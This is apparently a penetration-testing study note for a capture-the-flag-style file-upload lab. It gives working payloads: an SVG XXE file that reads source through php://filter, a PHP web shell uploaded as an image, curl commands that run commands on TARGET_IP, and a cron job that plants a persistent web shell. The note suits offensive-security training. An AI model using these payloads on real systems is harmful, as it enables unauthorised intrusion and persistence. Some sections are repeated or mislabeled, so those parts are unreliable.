```markdown
---
tags:
  - cpts
  - penetration-testing
  - file-upload-attacks
date: "2023-11-09"
status: complete
difficulty: advanced
---

# Skills Assessment - File Upload Attacks Walkthrough

> **🎯 Objective:** Complete attack chain combining multiple bypass techniques to achieve RCE and retrieve the flag from `/`.

## 📋 Overview

**Objective:** Exploit upload form to read the flag found at root directory "/".

**Target:** Contact form with image upload functionality that employs multiple security layers:
- Extension validation (blacklist + whitelist)
- Content-Type validation 
- MIME-Type validation
- File size restrictions

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Navigate to website root page and identify "Contact Us" section
```

**Key Observations**
```
✅ Image uploads work immediately
🔒 Upload directory path hidden (base64 encoding)
🎯 Direct file execution likely possible
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Insufficient extension validation | Allows malicious files to bypass security checks | High |
| Weak content-type validation | Enables SVG uploads which can contain executable code | Medium |
| Direct file access | Uploaded files accessible via direct URL without restrictions | Low |

### Misconfiguration Checklist
- [x] Inadequate extension whitelist
- [x] Permissive Content-Type validation
- [ ] Predictable file naming patterns

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Extension Bypass Discovery
```bash
# Burp Suite setup and configuration
POST /upload.php HTTP/1.1
Content-Type: multipart/form-data; boundary=--boundary

----boundary
Content-Disposition: form-data; name="uploadFile"; filename="test§.jpg§"
Content-Type: image/jpeg

[file content]
----boundary--
```

**Discovered Allowed Extensions:**
```
✅ .pht   - "Only images are allowed" (not "Extension not allowed")
✅ .phtm  - "Only images are allowed" 
✅ .phar  - "Only images are allowed"
✅ .pgif  - "Only images are allowed"
```

### Attack Vector 2: Content-Type Bypass Discovery
```bash
# Payload Position
Content-Type: §image/jpeg§

# Successful Content-Types
✅ image/jpg     - Upload successful (190+ bytes response)
✅ image/jpeg    - Upload successful  
✅ image/png     - Upload successful
✅ image/svg+xml - Upload successful ⭐ (Key finding!)
❌ Others        - "Only images are allowed" (190 bytes)
```

### Attack Vector 3: Source Code Disclosure via XXE
```bash
# SVG XXE Payload Creation
cat << 'EOF' > shell.svg
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=upload.php"> ]>
<svg>&xxe;</svg>
EOF

# Upload Process
mv shell.svg shell.jpeg
POST /upload.php HTTP/1.1
Content-Type: multipart/form-data; boundary=--boundary

----boundary
Content-Disposition: form-data; name="uploadFile"; filename="shell.svg"
Content-Type: image/svg+xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=upload.php"> ]>
<svg>&xxe;</svg>
----boundary--
```

### Attack Vector 4: Web Shell Upload and Execution
```bash
# Combined Attack Payload
cat << 'EOF' > shell.phar.svg
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=upload.php"> ]>
<svg>&xxe;</svg>
<?php system($_REQUEST['cmd']); ?>
EOF

# Upload Process
mv shell.phar.svg shell.phar.jpeg
POST /upload.php HTTP/1.1
Content-Type: multipart/form-data; boundary=--boundary

----boundary
Content-Disposition: form-data; name="uploadFile"; filename="shell.phar.svg"
Content-Type: image/svg+xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=upload.php"> ]>
<svg>&xxe;</svg>
<?php system($_REQUEST['cmd']); ?>
----boundary--
```

### Command Execution
```bash
# Calculate file location using date pattern
YMD=$(date +%y%m%d)
echo "Shell location: /contact/user_feedback_submissions/${YMD}_shell.phar.svg"

# Test command execution
curl "http://TARGET_IP:PORT/contact/user_feedback_submissions/221130_shell.phar.svg?cmd=ls+/"
```

### Flag Retrieval
```bash
curl "http://TARGET_IP:PORT/contact/user_feedback_submissions/221130_shell.phar.svg?cmd=cat+/flag_2b8f1d2da162d8c44b3696a1dd8a91c9.txt"
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Calculate file location using date pattern
YMD=$(date +%y%m%d)
echo "Shell location: /contact/user_feedback_submissions/${YMD}_shell.phar.svg"

# Test command execution
curl "http://TARGET_IP:PORT/contact/user_feedback_submissions/221130_shell.phar.svg?cmd=whoami"
```

### Persistence & Lateral Movement
```bash
# Add cron job for persistence
echo "* * * * * /usr/bin/php -r 'file_put_contents(\\"/var/www/html/shell.php\\", \\"<?php system($_GET[\\'cmd\\\']); ?>\\" );'" | crontab -
```

---

## 🗺️ Exam Mental Model

```text
Skills Assessment -> File Upload Attacks -> Reconnaissance -> Extension Bypass -> Content-Type Bypass -> XXE Attack -> Web Shell Deployment -> Command Execution -> Flag Retrieval
```

> [!SUCCESS] File Upload Rule of Thumb
> Always test for multiple bypass techniques and chain vulnerabilities to achieve RCE.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Extension Bypass | Monitor upload directory for unexpected file types | Implement strict whitelist validation |
| Content-Type Bypass | Log HTTP headers for suspicious content-types | Validate actual file content matches declared type |
| XXE Attack | Detect XML parsing anomalies | Disable external entity references in XML parsers |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Multiple weak controls can be chained to achieve RCE.
> 2. Complex regex patterns often contain logical flaws.
> 3. SVG files blur the line between data and executable content.
> 4. Source code disclosure enables targeted attacks.

---

## 🔗 Related Topics

- [[File Upload Vulnerabilities]]
- [[Content-Type Bypass Techniques]]
- [[XXE Attacks]]

---

## 🧪 Practice

- [ ] HTB Room: FileUploadChallenge
- [ ] CTF Challenge: XXEExploit
```

This structured format ensures all critical aspects of the file upload attack are covered in a concise and exam-focused manner.